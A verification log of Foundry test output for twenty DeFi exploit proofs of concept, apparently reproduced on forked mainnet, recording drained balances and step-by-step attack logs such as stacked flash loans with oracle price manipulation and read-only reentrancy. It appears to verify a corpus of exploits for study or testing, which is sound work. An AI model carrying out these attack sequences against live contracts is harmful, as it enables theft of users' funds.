# Verification log — actual forge output

Every block below is copied from the run on the build machine (forge 1.10.1, public archive RPCs, 2026-12-14).
Compiler warnings are stripped; the test result line and the test's own logs are verbatim.

## 01-access-control

```
Suite result: FAILED. 0 passed; 1 failed; 0 skipped; finished in 9.56s (9.44s CPU time)
```

The repo PoC drains 14.445541086626480232 liquidETH from nine real allowances and then reverts inside
`PoolManager.swap` (Uniswap V4 cash-out), so its own assertion never runs. The drain was therefore verified with a
minimal independent test of the same mechanism (`solve()` against victim `0x0ec7E8C2DDdEC157589208D19feF4927607CCfD1`):

```
[PASS] testDrainOneAllowance() (gas: 766469)
Logs:
  victim liquidETH balance: 0.009912991721213508
  victim allowance to queue: 0.345721944556896146
  attacker liquidETH received: 0.009912991721213508
```

## 02-unprotected-init

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 992.50ms (862.66ms CPU time)
Logs:
  Attacker Before exploit USDC Balance: 0.000000
  USDC drained from 3 reconstructed victims: 32.555561
  Attacker After exploit USDC Balance: 32.555561
```

## 03-signature-nonce

```
Suite result: ok. 3 passed; 0 failed; 0 skipped; finished in 14.50s (28.50s CPU time)
Logs:
  5a79 leg USDC gain: 1877.419234
```

## 04-spot-price-manipulation

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 103.86s (103.54s CPU time)
Logs:
  1. approveAll
  2. flashLoan
  2.1 aave flashloan WETH and WBTC
  2.2 sparkPool flashloan WETH and WBTC
  2.3 morphoBlueFlashLoan flashloan sUSDE USDE DAI
  2.4 FRAX_USDC_Pair flashloan USDC and FRAX
  2.5 BalancerVault flashloan USDC
  2.6 makerDaoFlash flashloan DAI
  Attacker WETH balance after flashloan: 328542.218830623446229345
  Attacker WBTC balance after flashloan: 19779.79338310
  Attacker sUSDE balance after flashloan: 301738880.017013808137779682
  Attacker USDE balance after flashloan: 236934023.171356495803977358
  Attacker DAI balance after flashloan: 600786052.157846064524359193
  Attacker FRAX balance after flashloan: 60000000.000000000000000000
  Attacker USDC balance after flashloan: 15000000.000000
  Attacker GHO balance after flashloan: 4627557.475392554171233727
  Attacker flashloan USD value: 3654670848.630290984440057460

    3. Make bad debt (during liquidation process) position by sUSDE price manipulation
  3.1 drive down sUSDE price
  sUSDE price before 103040982
  sUSDE price after 98821237
  sUSDE price change ratio : 0.04095210

    3.3 transfer WETH to toBeLiquidatedHelper contract and create sUSDE debt position to max ltv
  -------------------------------helper contract open position -----------------------------------
  to be liquidated position debt value: 1990206277.51401108
  current ltv: 0.8500
  maxLtv: 0.8500
  current healthFactor: 1.058823529411764705

    3.4 liquidation threshold reached by withdraw collateral
  current ltv: 0.9000
  maxLtv: 0.8500
  current healthFactor: 1.000000000000000000
  ------------------------helper contract was ready to be liquidated ------------------------------
  3.5 drive up sUSDE price
  sUSDE price before 98821237
  sUSDE price after 103183678
  sUSDE price change ratio : 0.04414477

    4. liquidate helper contract to theft assets from protocol
  total collateral value: 2211340308.34890120
  total debt value: 2078063480.34870642
  current ltv: 0.9397
  health factor: 0.957721598177572232
  bad debt ratio: 0.0336

    4.1 repeat liquidate helper contract

    4.2 withdraw deposited collateral from uwuLendPool

  attacker stolen uSUSDE balance: 65202095.779140236357199175
  stolen uSUSDE value: 67277920.55799965

    4.3 Borrowing other assets with stolen sUSDE

    4.4 swap assets to repay flashloan

  attacker profit: 811.502535547655653417
```

## 05-share-inflation

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 39.92s (39.63s CPU time)
Logs:
  Attacker wstETH balance after exploit: 33.538664799002267467
  Attacker aEthWETH balance after exploit: 98.969695913405122899
  Attacker DAI balance after exploit: 200.094287736946980059
  Attacker sDAI balance after exploit: 16161.480100000000000000
  Attacker aEthDAI balance after exploit: 1302.840070263627457089
  Attacker aEthUSDC balance after exploit: 5108.839054
  Attacker aEthUSDT balance after exploit: 26082.605241
  Attacker USDC balance after exploit: 50.000000
```

## 06-accounting-drift

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 3.44s (3.10s CPU time)
Logs:
  Attacker DAI balance after exploit: 8877507.348306697267428294
```

## 07-rounding

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 2.29s (2.04s CPU time)
Logs:
  attacker ETH before: 0.000000000000000000
  attacker ETH after (net profit): 70.830977367697708372
```

## 08-reward-debt

```
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 254.84s (252.85s CPU time)
Logs:
  pool CHAIN before: 37939291.055915028061913887
  CHAIN bought on DEX: 382427.115095435822679862
  recycle rounds: 361
  inflated shares: 37071944.236267557655673590
  CHAIN drained: 36007148.334503496028863428
  pool CHAIN after: 1933142.721411532033050459
```

## 09-readonly-reentrancy

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 274.08ms (57.71ms CPU time)
Logs:
  1. Borrow 50,000 wstETH and 60,000 WETH from Aave as a flashloan.
  2. Add 1,100 ETH to steCRV pool to mint 1,023 steCRV.
  3. Add 50,000 wstETH and 57,000 WETH to the Balancer B-stETH-STABLE pool to mint 109,517 B-stETH-STABLE
  4. Deposit 1,000 steCRV and 233 B-stETH-STABLE as collateral into Sturdy.
  5. Borrow 513 WETH from Sturdy.
  6. Remove 109,284 B-stETH-STABLE from the Balancer B-stETH-STABLE pool to receive wstETH and WETH.
  Before Read-Only-Reentrancy Collateral Price 	: 1.034659153774359740
  In Read-Only-Reentrancy Collateral Price 	: 3.008014050489596735
  7. set steCRV as non-collateral during the manipulation.
  After Read-Only-Reentrancy Collateral Price 	: 1.034659153774359743
  8. Withdraw 1,000 steCRV from Sturdy.
  9. attacker liquidates their position to reclaim collateral with 236 WETH
  10. Remove 233 B-stETH-STABLE from the Balancer B-stETH-STABLE pool to receive 106 wstETH and 120 WETH.
  Attacker WETH balance after exploit: 217.702947457148592295
```

## 10-cei-reentrancy

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.41s (1.22s CPU time)
Logs:
  Exploiter WETH balance before attack: 0.000000000000000000
  Exploiter WETH balance after attack: 52.133956080457251524
```

## 11-liquidation-logic

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 2.65s (2.55s CPU time)
Logs:
  taker cbETH gained: 48.127374524782937205
  taker WETH spent: 3.474032191998137190
  net ETH-equivalent drained: 44.653342332784800015
```

## 12-bridge-message-auth

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.13s (1.00s CPU time)
Logs:
  Attackers can copy the original user's transaction calldata and replacing the receive address with a personal one.
  We mock how attackers/whitehats replay the calldata at block 15259100
  Attacker WBTC Balance: 0.00000000
  Attacker claim 100 WBTC from NomadBridge...
  Attacker WBTC Balance: 100.00000000
```

## 13-decimal-mismatch

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 12.00s (11.87s CPU time)
Logs:
  Attacker Before exploit cbBTC Balance: 0.00045757
  cbBTC gained through decimal mismatch: 0.92610395
  Attacker After exploit cbBTC Balance: 0.92656152
```

## 14-precision-loss

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 50.12s (49.76s CPU time)
Logs:
  [End] Attacker ETH balance before exploit: 79228162514.264337593543950335
  [End] Attacker eXRD balance before exploit: 0.000000000000000000
  [End] Attacker USDC balance before exploit: 0.000000
  [End] Attacker USDT balance before exploit: 0.000000
  [End] Attacker DAI balance before exploit: 0.000000000000000000
  [End] Attacker LINK balance before exploit: 0.000000000000000000
  [End] Attacker WBTC balance before exploit: 0.00000000
  [End] Attacker Spell balance before exploit: 0.000000000000000000
  [End] Attacker MKR balance before exploit: 0.000000000000000000
  [End] Attacker CRV balance before exploit: 0.000000000000000000
  [End] Attacker YFI balance before exploit: 0.000000000000000000
  [End] Attacker Sushi balance before exploit: 0.000000000000000000
  [End] Attacker Matic balance before exploit: 0.000000000000000000
  [End] Attacker COMP balance before exploit: 0.000000000000000000
  [End] Attacker CVX balance before exploit: 0.000000000000000000
  =====================
  [End] Attacker ETH balance after exploit: 79228162518.810524357934278742
  [End] Attacker eXRD balance after exploit: 484747.552145288499561921
  [End] Attacker USDC balance after exploit: 13409.070847
  [End] Attacker USDT balance after exploit: 13504.300602
  [End] Attacker DAI balance after exploit: 13413.796569932726805687
  [End] Attacker LINK balance after exploit: 1135.319341267465400134
  [End] Attacker WBTC balance after exploit: 0.24367467
  [End] Attacker Spell balance after exploit: 24541399.146686254066632301
  [End] Attacker MKR balance after exploit: 5.300872624261555239
  [End] Attacker CRV balance after exploit: 57708.357687907262040444
  [End] Attacker YFI balance after exploit: 2.321558868899811099
  [End] Attacker Sushi balance after exploit: 21675.802738007338325583
  [End] Attacker Matic balance after exploit: 29545.864612002665527080
  [End] Attacker COMP balance after exploit: 302.438865777541340250
  [End] Attacker CVX balance after exploit: 6149.431724488770365397
```

## 15-unchecked-return

```
Suite result: FAILED. 0 passed; 1 failed; 0 skipped; finished in 363.83ms (172.02ms CPU time)
```

## 16-fee-on-transfer

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.66s (1.46s CPU time)
Logs:
  Attacker Before exploit USDC Balance: 0.000000000000000000
  USDC profit: 111102.040333740421272058
  Attacker After exploit USDC Balance: 111102.040333740421272058
```

## 17-state-machine

```
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 23.15s (43.73s CPU time)
Logs:
  USDC drained from pool : 1013353611686
  Pool USDC balance after : 0
```

## 18-oracle-staleness

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 13.65s (12.31s CPU time)
Logs:
  Attacker Before exploit WHYPE Balance: 0.000000000000000000
  WHYPE drained from reserve: 425.521620381705945356
  WHYPE net profit to attacker: 397.021620381705945356
  Attacker After exploit WHYPE Balance: 397.021620381705945356
```

## 19-governance-flashloan

```
Suite result: FAILED. 0 passed; 1 failed; 0 skipped; finished in 10.86s (10.54s CPU time)
Logs:
  factory.feeToSetter now: 0x5615dEB798BB3E4dFa0139dFa1b3D433Cc23b72f
```

## 20-arbitrary-call

```
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 12.50s (12.34s CPU time)
Logs:
  WETH balance before attack: 0
  WETH balance after  attack: 100000000000000000000
```

